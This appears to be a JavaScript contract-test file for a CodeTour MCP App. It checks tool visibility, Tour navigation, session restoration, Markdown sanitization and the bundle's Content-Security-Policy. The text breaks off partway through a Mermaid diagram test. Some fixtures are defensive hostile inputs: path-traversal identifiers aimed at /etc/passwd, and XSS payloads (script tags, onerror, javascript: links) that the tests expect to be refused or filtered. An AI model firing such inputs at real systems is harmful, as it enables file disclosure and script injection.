/**
 * Real MCP protocol contract tests of the single CodeTour MCP App.
 * Uses the official MCP v2 Client and Streamable HTTP transport against real
 * Git workspace fixtures. Browser rendering itself is tested with the
 * unmodified upstream ext-apps/basic-host (manual host run, see README).
 *
 * Seams (spec #457 testing decision 1): tool discovery and metadata, resource
 * read, initial selection, navigation on a real two-step Tour, empty Tour,
 * invalid identifiers and out-of-workspace access refused without mutating
 * the selection (ticket #460); sanitized rich HTML and images through the
 * shared ADR 0007 pipeline, hostile-markup filtering, the bundle's CSP with
 * its per-read script nonce, and unavailable-image degradation (ticket #466);
 * Mermaid diagrams drawn as sanitized SVG through the shared renderer, the
 * bundle's zoom/reset controls, invalid-syntax diagnostics and hostile-fence
 * sandboxing (ticket #467);
 * code reading — cible, Tour Anchor, Code Provenance, invalid-anchor and
 * unavailable-code cases, Changes Tour diffs and Step Diff Links from the
 * persisted snapshots despite local modifications, and the Host file URL of
 * an openable target (ticket #468);
 * the shared reading-session model — explicit session association, the
 * selection revision, view isolation, same-session restoration and stale
 * response rejection (ticket #464).
 */
import test from "node:test";
import assert from "node:assert/strict";
import { spawn, execFileSync } from "node:child_process";
import { mkdtempSync, mkdirSync, writeFileSync, rmSync, realpathSync, renameSync, readFileSync, symlinkSync } from "node:fs";
import { createServer } from "node:net";
import os from "node:os";
import path from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { Client, StreamableHTTPClientTransport } from "@modelcontextprotocol/client";
import { RESOURCE_MIME_TYPE } from "@modelcontextprotocol/ext-apps/server";

const packageDir = path.dirname(fileURLToPath(import.meta.url));
const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

/** Git in a fixture workspace (ticket #468 fixtures commit real snapshots). */
function git(root, ...args) {
  // Fixture commits must work without the developer's global Git identity.
  return execFileSync("git", [
    "-c", "user.name=CodeTour tests",
    "-c", "user.email=codetour-tests@example.invalid",
    ...args
  ], { cwd: root, encoding: "utf8" }).trim();
}

// A real 1x1 PNG, written into the fixture workspace like a Tour author's image
// (ticket #466).
const TINY_PNG_BASE64 =
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+/lO0AAAAASUVORK5CYII=";

async function unusedPort() {
  const net = createServer();
  await new Promise(resolve => net.listen(0, "127.0.0.1", resolve));
  const port = net.address().port;
  await new Promise(resolve => net.close(resolve));
  return port;
}

const listeningPattern = /CodeTour MCP Apps listening at (http:\/\/127\.0\.0\.1:\d+\/mcp)/;

/** Wait for the server's own bind callback, not a fixed boot-time guess. */
async function waitForListening(child, logs) {
  return new Promise((resolve, reject) => {
    let settled = false;
    const finish = (callback, value) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      child.stderr.off("data", onData);
      child.off("exit", onExit);
      callback(value);
    };
    const onData = () => {
      const match = logs().match(listeningPattern);
      if (match) finish(resolve, match[1]);
    };
    const onExit = (code, signal) => finish(reject, new Error(
      `MCP HTTP server exited before ready (${code ?? signal})\n${logs()}`
    ));
    const timer = setTimeout(() => finish(reject, new Error(
      `MCP HTTP server did not report listening within 60000ms\n${logs()}`
    )), 60_000);
    child.stderr.on("data", onData);
    child.once("exit", onExit);
    if (child.exitCode !== null || child.signalCode !== null) {
      onExit(child.exitCode, child.signalCode);
    } else {
      onData();
    }
  });
}

/** After the bind is announced, allow only a small handshake retry budget. */
async function connectEventually(url, logs, child, attempts = 20) {
  let latest;
  for (let attempt = 0; attempt < attempts; attempt++) {
    if (child.exitCode !== null || child.signalCode !== null) {
      throw new Error(
        `MCP HTTP server exited before ready (${child.exitCode ?? child.signalCode})\n${logs()}`
      );
    }
    const client = new Client({ name: "CodeTour MCP smoke", version: "0.1.0" });
    try {
      await client.connect(new StreamableHTTPClientTransport(new URL(url)));
      return client;
    } catch (error) {
      latest = error;
      await client.close().catch(() => {});
      await sleep(100);
    }
  }
  throw new Error(
    "Cannot connect MCP HTTP server: " + String(latest?.cause ?? latest) + "\n" + logs()
  );
}

/** The real two-step Tour fixture the contract navigates (ticket #460). */
const twoStepTour = {
  title: "Protocol fixture",
  steps: [
    { title: "Beginning", description: "First description", file: "src/first.ts", line: 1 },
    { title: "Next", description: "Second description", file: "src/second.ts", line: 2 }
  ]
};

/** The identifier discovery assigns to a Tour file of the fixture workspace. */
function tourId(root, name) {
  const canonicalRoot = realpathSync.native(root);
  return pathToFileURL(path.join(canonicalRoot, ".tours", name)).toString();
}

test("Tour IDs canonicalize an aliased fixture root (ADR 0037)", () => {
  const root = realpathSync.native(mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-alias-")));
  const alias = root + "-alias";
  symlinkSync(root, alias, process.platform === "win32" ? "junction" : "dir");
  try {
    assert.equal(tourId(alias, "sample.tour"), tourId(root, "sample.tour"));
  } finally {
    rmSync(alias, { force: true, recursive: true });
    rmSync(root, { force: true, recursive: true });
  }
});

test("HTTP readiness allows a slow server boot on the same loopback address", { timeout: 60000 }, async () => {
  await withMcpAppServer(null, async ({ client }) => {
    assert.ok((await client.listTools()).tools.length > 0);
  }, {
    "slow-boot.cjs": "const start = Date.now(); while (Date.now() - start < 6000) {}\n"
  }, root => ({
    NODE_OPTIONS: `--require ${JSON.stringify(path.join(root, "slow-boot.cjs"))}`
  }));
});

test("HTTP readiness reports an early server exit with its diagnostics", { timeout: 10000 }, async () => {
  await assert.rejects(withMcpAppServer(null, async () => {}, {
    "exit.cjs": "console.error('fixture boot failed'); process.exit(17);\n"
  }, root => ({
    NODE_OPTIONS: `--require ${JSON.stringify(path.join(root, "exit.cjs"))}`
  })), error => {
    assert.match(String(error), /MCP HTTP server exited before ready \(17\)/);
    assert.match(String(error), /fixture boot failed/);
    return true;
  });
});

test("HTTP connection diagnostics retain the socket cause", async () => {
  const port = await unusedPort();
  const child = { exitCode: null, signalCode: null };
  await assert.rejects(
    connectEventually(`http://127.0.0.1:${port}/mcp`, () => "fixture diagnostics", child, 1),
    error => {
      assert.match(String(error), /ECONNREFUSED/);
      assert.match(String(error), /fixture diagnostics/);
      return true;
    }
  );
});

/**
 * The reading flow of the View since ticket #461: a user action opens the
 * reader (`show_codetour`, whose minimal result carries no reading data), then
 * the View fetches the current reading itself through the app-only
 * `codetour_reading` tool. Returns the reading result the View renders.
 */
async function openAndRead(client, sessionId) {
  const opened = await client.callTool({
    name: "show_codetour",
    arguments: sessionId ? { sessionId } : {}
  });
  assert.notEqual(opened.isError, true);
  // The opening result is the minimal acknowledgement (#461): it carries the
  // opaque session identity, not reading data. The View fetches the reading
  // itself through the app-only codetour_reading tool, presenting that
  // identity explicitly (ticket #464).
  const id = opened.structuredContent?.sessionId;
  assert.ok(id, "the minimal opening returned a session identity");
  const reading = await client.callTool({ name: "codetour_reading", arguments: { sessionId: id } });
  assert.notEqual(reading.isError, true);
  return reading;
}

/**
 * Boots the MCP App server on Streamable HTTP loopback against a real Git
 * workspace fixture holding `tourFiles` (file name → Tour JSON, or null for a
 * workspace without any Tour) plus optional extra `files` (workspace-relative
 * path → string or Buffer, e.g. a Tour author's image), connects the official
 * MCP client and runs `fn({ client, root })`. Server, client and fixture are
 * always cleaned up. One shared seam for every contract test (#460, #466).
 * `envForRoot` optionally maps the fixture root to extra server environment
 * (ticket #465 points the CODETOUR_ACP_* escape hatch at the fake agent).
 */
async function withMcpAppServer(tourFiles, fn, files = {}, envForRoot = null) {
  // Canonical spelling: the server resolves the workspace through its native
  // real path (macOS /private/... and the Windows long form, not an 8.3 alias).
  const root = realpathSync.native(mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-")));
  const port = await unusedPort();
  let child;
  let closed;
  let client;
  let stderr = "";
  try {
    execFileSync("git", ["init", "-q", root]);
    if (tourFiles) {
      mkdirSync(path.join(root, ".tours"));
      for (const [name, tour] of Object.entries(tourFiles)) {
        writeFileSync(path.join(root, ".tours", name), JSON.stringify(tour));
      }
    }
    for (const [relative, content] of Object.entries(files)) {
      const target = path.join(root, relative);
      mkdirSync(path.dirname(target), { recursive: true });
      writeFileSync(target, content);
    }
    const extraEnv = typeof envForRoot === "function" ? envForRoot(root) : (envForRoot ?? {});
    child = spawn(process.execPath, ["--import", "tsx", "main.ts", "--http"], {
      cwd: packageDir,
      env: { ...process.env, PORT: String(port), CODETOUR_WORKSPACE: root, ...extraEnv },
      stdio: ["ignore", "ignore", "pipe"]
    });
    closed = new Promise(resolve => child.once("close", resolve));
    child.stderr.setEncoding("utf8");
    child.stderr.on("data", chunk => { stderr += chunk; });
    const url = await waitForListening(child, () => stderr);
    client = await connectEventually(url, () => stderr, child);
    await fn({ client, root });
  } finally {
    await client?.close().catch(() => {});
    if (child) {
      if (child.exitCode === null && child.signalCode === null) child.kill();
      await closed;
    }
    rmSync(root, { force: true, recursive: true, maxRetries: 50, retryDelay: 100 });
  }
}


test("official MCP client discovers the app tools and loads the same UI resource", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client }) => {
    const tools = (await client.listTools()).tools;
    const opening = tools.find(t => t.name === "show_codetour");
    const selection = tools.find(t => t.name === "codetour_step");
    assert.equal(opening?._meta?.ui?.resourceUri, "ui://codetour/reader");
    assert.deepEqual(selection?._meta?.ui?.visibility, ["app"]);

    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    assert.equal(resource.contents[0]?.mimeType, RESOURCE_MIME_TYPE);
    assert.match(resource.contents[0]?.text ?? "", /CodeTour MCP App/);
  });
});

test("show_codetour declares app-only visibility, global and thread Entrypoints and the reader resource (ticket #460)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client }) => {
    const tools = (await client.listTools()).tools;
    const opening = tools.find(t => t.name === "show_codetour");
    assert.ok(opening, "show_codetour is discovered");
    // The reader opens on a user action from the Host's own UI — global
    // (app list) and thread (inside a conversation) — never forced by ACP.
    assert.deepEqual(opening._meta?.ui?.entrypoints, [{ type: "global" }, { type: "thread" }]);
    // App-only visibility: the model neither sees nor calls the opening tool.
    assert.deepEqual(opening._meta?.ui?.visibility, ["app"]);
    assert.equal(opening._meta?.ui?.resourceUri, "ui://codetour/reader");
    // A user action opens the view with no arguments.
    assert.deepEqual(opening.inputSchema?.required ?? [], []);

    // The view's own data tool stays app-only and declares no Entrypoint.
    const selection = tools.find(t => t.name === "codetour_step");
    assert.ok(selection, "codetour_step is discovered");
    assert.deepEqual(selection._meta?.ui?.visibility, ["app"]);
    assert.equal(selection._meta?.ui?.resourceUri, "ui://codetour/reader");
    assert.equal(selection._meta?.ui?.entrypoints, undefined);
  });
});

test("the view fetches the current reading itself through an app-only data tool (ticket #461)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client, root }) => {
    const tools = (await client.listTools()).tools;
    const reading = tools.find(t => t.name === "codetour_reading");
    assert.ok(reading, "codetour_reading is discovered");
    // App-only: the model neither sees nor calls the view's own data tool.
    assert.deepEqual(reading._meta?.ui?.visibility, ["app"]);
    assert.equal(reading._meta?.ui?.resourceUri, "ui://codetour/reader");
    assert.equal(reading._meta?.ui?.entrypoints, undefined);
    // The view presents the session identity the opening issued (#464); the
    // schema keeps it optional so the tool stays discoverable, and the server
    // demands it explicitly at call time rather than inferring a reader.
    assert.deepEqual(reading.inputSchema?.required ?? [], []);

    // The view's own fetch returns the current reading: the Tour catalogue,
    // the selection, and the step the view renders. It first opens a session
    // to obtain the identity, then fetches through the app-only tool (#461).
    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    const sessionId = opened.structuredContent?.sessionId;
    const current = await client.callTool({ name: "codetour_reading", arguments: { sessionId } });
    assert.notEqual(current.isError, true);
    assert.equal(current.structuredContent?.selectedTourId, tourId(root, "sample.tour"));
    assert.equal(current.structuredContent?.selectedIndex, 0);
    assert.equal(current.structuredContent?.step?.title, "Beginning");
    // Since ticket #468 the target is spelled with its resolved anchor line.
    assert.equal(current.structuredContent?.step?.target, "src/first.ts:1");
    assert.equal(current.structuredContent?.tours?.length, 1);
    assert.equal(current.structuredContent?.tours?.[0]?.steps?.length, 2);
  });
});

test("show_codetour returns a minimal opening acknowledgement with a text fallback and no reading data (ticket #461)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client }) => {
    // The opening result itself, not the View's subsequent data fetch.
    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    // Text fallback for clients that do not support MCP Apps: the opening
    // still answers with a readable acknowledgement.
    const text = opened.content?.find(item => item.type === "text")?.text;
    assert.equal(typeof text, "string");
    assert.ok(text.length > 0, "the opening acknowledgement carries a text fallback");
    // Minimal: no reading data travels in the opening result, so a Host has
    // nothing graphical to re-inject into a later model message —
    // structuredContent included. The View fetches the reading itself through
    // the app-only codetour_reading tool instead.
    // Minimal: the only structured field is the opaque session identity the
    // View presents back on every app-only call (#464) — no reading data.
    assert.deepEqual(Object.keys(opened.structuredContent ?? {}), ["sessionId"], "the opening result carries only the session identity, no reading data");
    assert.equal(typeof opened.structuredContent?.sessionId, "string");
    const serialized = JSON.stringify(opened);
    assert.doesNotMatch(serialized, /Protocol fixture|Beginning|Next|First description|Second description|src\/first\.ts|src\/second\.ts/, "no catalogue, step, description or target data in the opening result");
    assert.doesNotMatch(serialized, /selectedTourId|selectedIndex|descriptionHtml|"tours"|"step"/, "no reading fields in the opening result");
  });
});

test("sentinel data stays out of the model-facing catalogue and the opening result (ticket #461)", { timeout: 60000 }, async () => {
  // Ticket #461, criterion 3 (MCP seam): with sentinel data planted in a real
  // Tour, observe the tool catalogue and the opening result. No graphical tool
  // is model-visible, and the opening result carries nothing a Host could
  // re-inject into a later model message — structuredContent included.
  const sentinelTour = {
    title: "SENTINEL_TOUR_TITLE_7f3a9b",
    steps: [
      { title: "SENTINEL_STEP_TITLE_2c4d6e", description: "SENTINEL_DESCRIPTION_8a1b3c", file: "src/sentinel.ts", line: 1 },
      { title: "SENTINEL_OTHER_STEP_5e7f9a", description: "Second sentinel description.", file: "src/other.ts", line: 2 }
    ]
  };
  await withMcpAppServer({ "sentinel.tour": sentinelTour }, async ({ client }) => {
    // Catalogue observation: every tool bound to the reader resource is
    // app-only, so a compliant Host presents none of them to the model.
    const tools = (await client.listTools()).tools;
    const graphical = tools.filter(t => t._meta?.ui?.resourceUri === "ui://codetour/reader");
    assert.deepEqual(
      graphical.map(tool => tool.name).sort(),
      ["codetour_agent", "codetour_ask", "codetour_close", "codetour_reading", "codetour_release", "codetour_review_ask", "codetour_review_comment", "codetour_review_comments", "codetour_step", "codetour_stop", "show_codetour"],
      "the sentinel observes the complete graphical catalogue, including all conversation tools"
    );
    for (const tool of graphical) {
      assert.deepEqual(tool._meta?.ui?.visibility, ["app"], tool.name + " is app-only");
      if (tool.name !== "show_codetour") {
        assert.equal(tool._meta?.ui?.entrypoints, undefined, tool.name + " declares no Entrypoint");
      }
    }

    // Opening observation: the opening result carries no sentinel data.
    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    assert.doesNotMatch(JSON.stringify(opened), /SENTINEL_/, "no sentinel data in the opening result");
    const sessionId = opened.structuredContent?.sessionId;

    // The View's own fetch DOES carry the sentinels — proving they are live
    // data and the isolation above is not vacuous. These app-only results
    // travel to the app view, never to the model.
    const reading = await client.callTool({ name: "codetour_reading", arguments: { sessionId } });
    assert.notEqual(reading.isError, true);
    assert.match(JSON.stringify(reading), /SENTINEL_TOUR_TITLE_7f3a9b/);
    assert.match(JSON.stringify(reading), /SENTINEL_DESCRIPTION_8a1b3c/);

    // Navigation observation: navigating carries sentinels to the view only…
    const id = reading.structuredContent?.selectedTourId;
    const navigated = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 1 }
    });
    assert.notEqual(navigated.isError, true);
    assert.match(JSON.stringify(navigated), /SENTINEL_OTHER_STEP_5e7f9a/);

    // …and re-opening after navigation still re-injects nothing.
    const reopened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(reopened.isError, true);
    assert.doesNotMatch(JSON.stringify(reopened), /SENTINEL_/, "no sentinel data re-injected after navigation");
  });
});

test("the served UI bundle is self-contained: no external origin is loaded (ticket #460)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client }) => {
    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const html = resource.contents[0]?.text ?? "";
    assert.match(html, /CodeTour MCP App/);
    // A user action opens this bundle on local Streamable HTTP with no network
    // dependency: no script, stylesheet, image or frame loads from an external
    // origin. (URL strings inside inlined JavaScript, such as JSON Schema
    // identifiers, are not resource loads and are out of this assertion.)
    const externalLoads = html.match(/(?:src|href)\s*=\s*["'](?:https?:)?\/\/[^"']*["']/gi);
    assert.equal(externalLoads, null, "no external resource loads: " + JSON.stringify(externalLoads));
    assert.equal(/<script[^>]*\ssrc\s*=/i.test(html), false, "no external script tag");
    assert.equal(/<link[^>]*\shref\s*=/i.test(html), false, "no external stylesheet link");
    assert.equal(/<iframe[^>]*\ssrc\s*=/i.test(html), false, "no external frame");
  });
});

test("an empty Tour and a workspace without Tours report explicit empty states (ticket #460)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "empty.tour": { title: "Empty fixture", steps: [] } }, async ({ client, root }) => {
    // Opening a workspace whose only Tour has no steps is a safe, explicit
    // state — not an error and not a fabricated step.
    const opened = await openAndRead(client);
    const id = opened.structuredContent?.selectedTourId;
    const sessionId = opened.structuredContent?.sessionId;
    assert.equal(id, tourId(root, "empty.tour"));
    assert.equal(opened.structuredContent?.step, null);
    assert.equal(opened.structuredContent?.message, "This Tour has no steps.");

    // Direct selection of the empty Tour is safe too.
    const selected = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 0 }
    });
    assert.notEqual(selected.isError, true);
    assert.equal(selected.structuredContent?.selectedTourId, id);
    assert.equal(selected.structuredContent?.step, null);
    assert.equal(selected.structuredContent?.message, "This Tour has no steps.");
  });

  await withMcpAppServer(null, async ({ client }) => {
    // A workspace without any Tour says so explicitly.
    const opened = await openAndRead(client);
    assert.equal(opened.structuredContent?.selectedTourId, null);
    assert.equal(opened.structuredContent?.step, null);
    assert.equal(opened.structuredContent?.message, "No Tours in this workspace.");
    assert.deepEqual(opened.structuredContent?.tours, []);
  });
});

test("selections outside the Tour Workspace are refused without arbitrary access or state change (ticket #460)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client, root }) => {
    const first = await openAndRead(client);
    const id = first.structuredContent?.selectedTourId;
    const sessionId = first.structuredContent?.sessionId;
    await client.callTool({ name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 1 } });

    // Only Tour identifiers discovered in this workspace are accepted. A real
    // Tour from a different workspace is refused under both its alias and its
    // canonical spelling: an alias never escapes workspace confinement. Keep
    // the non-native spelling here deliberately; tourId supplies the other.
    const foreignRoot = realpathSync(mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-foreign-")));
    try {
      execFileSync("git", ["init", "-q", foreignRoot]);
      mkdirSync(path.join(foreignRoot, ".tours"));
      writeFileSync(path.join(foreignRoot, ".tours", "foreign.tour"), JSON.stringify({
        title: "Foreign fixture",
        steps: [{ title: "Foreign step", description: "Not in this workspace", file: "src/x.ts", line: 1 }]
      }));
      const foreignIds = new Set([
        pathToFileURL(path.join(foreignRoot, ".tours", "foreign.tour")).toString(),
        tourId(foreignRoot, "foreign.tour")
      ]);
      for (const foreignId of foreignIds) {
        const foreign = await client.callTool({
          name: "codetour_step", arguments: { sessionId, tourId: foreignId, stepIndex: 0 }
        });
        assert.equal(foreign.isError, true, "foreign alias refused: " + foreignId);
      }
    } finally {
      rmSync(foreignRoot, { force: true, recursive: true });
    }

    // Arbitrary system paths, traversal sequences and non-Tour files — inside
    // or outside the workspace — are not selectors and grant no file access.
    writeFileSync(path.join(root, "notes.md"), "not a Tour");
    const refusedIds = [
      "/etc/passwd",
      "../../etc/passwd",
      "file:///etc/passwd",
      pathToFileURL(path.join(root, "notes.md")).toString(),
      pathToFileURL(root).toString()
    ];
    for (const refusedId of refusedIds) {
      const refused = await client.callTool({
        name: "codetour_step", arguments: { sessionId, tourId: refusedId, stepIndex: 0 }
      });
      assert.equal(refused.isError, true, "refused identifier: " + refusedId);
    }

    // Invalid step identifiers on a real Tour are refused the same way.
    for (const stepIndex of [123, -1, 1.5]) {
      const refused = await client.callTool({
        name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex }
      });
      assert.equal(refused.isError, true, "refused step index: " + stepIndex);
    }

    // No refusal mutated the reading selection: reopening the same session
    // still reads the last validly selected step (#464 restore + #461 fetch).
    const after = await openAndRead(client, sessionId);
    assert.equal(after.structuredContent?.selectedTourId, id);
    assert.equal(after.structuredContent?.selectedIndex, 1);
    assert.equal(after.structuredContent?.step?.title, "Next");
  });
});

test("official MCP client navigates a real two-step Tour: opening, Next, Previous, direct selection, close and reopen (ticket #460)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client, root }) => {
    // Opening on a user action selects the first Tour's first step; the View
    // then fetches the data it renders itself (#461): title, position N/M and
    // file/line target.
    const first = await openAndRead(client);
    const id = first.structuredContent?.selectedTourId;
    const sessionId = first.structuredContent?.sessionId;
    assert.equal(id, tourId(root, "sample.tour"));
    assert.equal(first.structuredContent?.selectedIndex, 0);
    assert.equal(first.structuredContent?.step?.title, "Beginning");
    // Since ticket #468 the target is the Tour Anchor spelled by the shared
    // display decision: the cible with its resolved anchor line.
    assert.equal(first.structuredContent?.step?.target, "src/first.ts:1");
    assert.equal(first.structuredContent?.step?.line, 1);
    const listed = first.structuredContent?.tours?.find(tour => tour.id === id);
    assert.equal(listed?.title, "Protocol fixture");
    assert.equal(listed?.steps?.length, 2); // the view renders position "1 / 2"

    // Next: the view's Next button reads the step at selectedIndex + 1.
    const second = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.selectedIndex, 1); // position "2 / 2"
    assert.equal(second.structuredContent?.step?.title, "Next");
    assert.equal(second.structuredContent?.step?.target, "src/second.ts:2");
    assert.equal(second.structuredContent?.step?.line, 2);
    assert.equal(second.structuredContent?.step?.description, "Second description");

    // Previous: the view's Previous button reads the step at selectedIndex - 1.
    const previous = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 0 }
    });
    assert.notEqual(previous.isError, true);
    assert.equal(previous.structuredContent?.selectedIndex, 0);
    assert.equal(previous.structuredContent?.step?.title, "Beginning");
    assert.equal(previous.structuredContent?.step?.target, "src/first.ts:1");

    // Direct selection of the second step, then close and reopen the view:
    // presenting the same session identity restores the reading selection,
    // not reset to the first step.
    const direct = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 1 }
    });
    assert.notEqual(direct.isError, true);
    const reopened = await openAndRead(client, sessionId);
    assert.equal(reopened.structuredContent?.selectedTourId, id);
    assert.equal(reopened.structuredContent?.selectedIndex, 1);
    assert.equal(reopened.structuredContent?.step?.title, "Next");

    const missing = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 123 }
    });
    assert.equal(missing.isError, true);

    // A refused step leaves the current selection intact (ticket #459): the
    // next opening of the same session still reads the last validly selected
    // step — no reset, no mutation by the failed call (#464 restore + #461 fetch).
    const afterMissing = await openAndRead(client, sessionId);
    assert.equal(afterMissing.structuredContent?.selectedTourId, id);
    assert.equal(afterMissing.structuredContent?.selectedIndex, 1);
    assert.equal(afterMissing.structuredContent?.step?.title, "Next");
  });
});

test("rich Markdown and embedded images reach the reader through the shared ADR 0007 pipeline", { timeout: 60000 }, async () => {
  // Ticket #466, criterion 1: headings, lists, links, code blocks and embedded
  // images on a real Tour, produced by the one shared rendering pipeline —
  // observed at the MCP seam, not through internal structures.
  await withMcpAppServer({ "rich.tour": {
    title: "Rich fixture",
    steps: [
      {
        title: "Rich step",
        description: [
          "# Overview",
          "",
          "First paragraph with [a link](https://example.com/docs).",
          "",
          "- First idea",
          "- Second idea",
          "",
          "```ts",
          "const answer = 42;",
          "```",
          "",
          "![Architecture](images/tiny.png)"
        ].join("\n"),
        file: "src/first.ts",
        line: 1
      },
      { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
    ]
  } }, async ({ client }) => {
    const opened = await openAndRead(client);
    const step = opened.structuredContent?.step;
    assert.equal(step?.title, "Rich step");

    const html = step?.descriptionHtml;
    assert.equal(typeof html, "string", "the reading carries the shared pipeline's sanitized HTML");
    assert.match(html, /<h1>Overview<\/h1>/, "headings render");
    assert.match(html, /<ul>/, "lists render");
    assert.match(html, /<li>First idea<\/li>/);
    assert.match(html, /<a[^>]+href="https:\/\/example\.com\/docs"/, "links render");
    assert.match(html, /<pre><code/, "code blocks render");
    assert.match(html, /const answer = 42;/);
    assert.match(html, /<img[^>]+src="data:image\/png;base64,/, "the embedded image is inlined as a data: URI");
    assert.match(html, /alt="Architecture"/);

    // The prepared Markdown stays available for text-only fallbacks.
    assert.match(step?.description ?? "", /!\[Architecture\]\(data:image\/png;base64,/);
  }, { "images/tiny.png": Buffer.from(TINY_PNG_BASE64, "base64") });
});

test("dangerous markup is filtered and the served bundle loads nothing external", { timeout: 60000 }, async () => {
  // Ticket #466, criterion 2: scripts, attributes and dangerous URIs are
  // filtered by the shared sanitizer, and the bundle's own CSP allows no
  // external loading — observed through the official client, not internals.
  await withMcpAppServer({ "hostile.tour": {
    title: "Hostile fixture",
    steps: [
      {
        title: "Hostile step",
        description: [
          "# Safe heading",
          "",
          "<script>alert(1)</script>",
          "",
          "<img src=\"x\" onerror=\"alert(1)\">",
          "",
          "[Bad link](javascript:alert(1))",
          "",
          "<a href=\"javascript:alert(1)\">Bad raw link</a>",
          "",
          "Surviving text."
        ].join("\n"),
        file: "src/first.ts",
        line: 1
      }
    ]
  } }, async ({ client }) => {
    const opened = await openAndRead(client);
    const html = opened.structuredContent?.step?.descriptionHtml ?? "";
    assert.doesNotMatch(html, /<script|onerror=|href="javascript:/i, "scripts, event handlers and dangerous URI hrefs are filtered");
    assert.match(html, /<h1>Safe heading<\/h1>/, "filtering keeps the readable markup");
    assert.match(html, /Surviving text\./, "filtering keeps the readable text");

    // The served bundle declares a CSP that allows no external origin: the
    // single file inlines its script and styles, and images are data: URIs.
    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const bundle = resource.contents[0]?.text ?? "";
    const csp = bundle.match(/<meta[^>]+http-equiv="Content-Security-Policy"[^>]+content="([^"]+)"/i)?.[1];
    assert.ok(csp, "the bundle declares a Content-Security-Policy");
    assert.match(csp, /default-src 'none'/, "everything is denied by default");
    assert.match(csp, /img-src data:/, "images load from data: URIs only");
    assert.doesNotMatch(csp, /img-src[^;]*https?:/i, "no external image origin");
    assert.doesNotMatch(bundle, /<script[^>]+src="https?:/i, "no external script");
    assert.doesNotMatch(bundle, /<link[^>]+href="https?:/i, "no external stylesheet");

    // Scripts run under a fresh per-read nonce, never 'unsafe-inline': inline
    // event-handler attributes stay blocked by the CSP itself, so the bundle
    // keeps its script filtering even if the shared sanitizer ever regressed.
    const nonce = csp.match(/script-src 'nonce-([A-Za-z0-9_-]+)'/)?.[1];
    assert.ok(nonce, "script-src requires a nonce");
    assert.doesNotMatch(csp, /script-src[^;]*'unsafe-inline'/, "no unsafe-inline script source");
    assert.ok(
      bundle.includes(`<script type="module" crossorigin nonce="${nonce}">`),
      "the inlined module script carries the same nonce as the policy"
    );
  });
});

test("an existing Mermaid diagram reaches the reader as a sanitized SVG image through the shared pipeline", { timeout: 60000 }, async () => {
  // Ticket #467, criterion 1 (display): a captioned Mermaid fence in a real
  // Tour is drawn by the one shared description renderer (ADR 0045 rasterized
  // mode — the bundle has no Mermaid runtime of its own) and travels through
  // the shared ADR 0007 pipeline. Observed at the MCP seam, not internals.
  await withMcpAppServer({ "diagram.tour": {
    title: "Diagram fixture",
    steps: [
      {
        title: "Diagram step",
        description: [
          "# Architecture",
          "",
          "Before the diagram.",
          "",
          "**Diagram — Flow**",
          "```mermaid",
          "flowchart TD",
          "  A[Start] --> B[End]",
          "```",
          "",
          "After the diagram."
        ].join("\n"),
        file: "src/first.ts",
        line: 1
      },
      { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
    ]
  } }, async ({ client }) => {
    const opened = await openAndRead(client);
    const step = opened.structuredContent?.step;
    assert.equal(step?.title, "Diagram step");
    const html = step?.descriptionHtml ?? "";
    const image = html.match(/<img[^>]+src="data:image\/svg\+xml;base64,([A-Za-z0-9+/=]+)"[^>]*>/);
    assert.ok(image, "the Mermaid fence is drawn as an inline sanitized SVG image");
    assert.match(html, /alt="Diagram — Flow"/, "the caption becomes the image alt text");
    assert.match(html, /Before the diagram\./, "the text before the diagram survives");
    assert.match(html, /After the diagram\./, "the text after the diagram survives");

    const svg = Buffer.from(image[1], "base64").toString("utf8");
    assert.match(svg, /<svg/, "the data URI decodes to an SVG document");
    assert.match(svg, /Start/, "the diagram content is actually drawn");
    assert.doesNotMatch(svg, /<script|onload=|javascript:/i, "the drawn SVG is sanitized");

    // The prepared Markdown stays available as the text fallback.
    assert.match(step?.description ?? "", /!\[Diagram — Flow\]\(data:image\/svg\+xml;base64,/);

    // Navigation past the diagram step and back still works.
    const id = opened.structuredContent?.selectedTourId;
    const sessionId = opened.structuredContent?.sessionId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
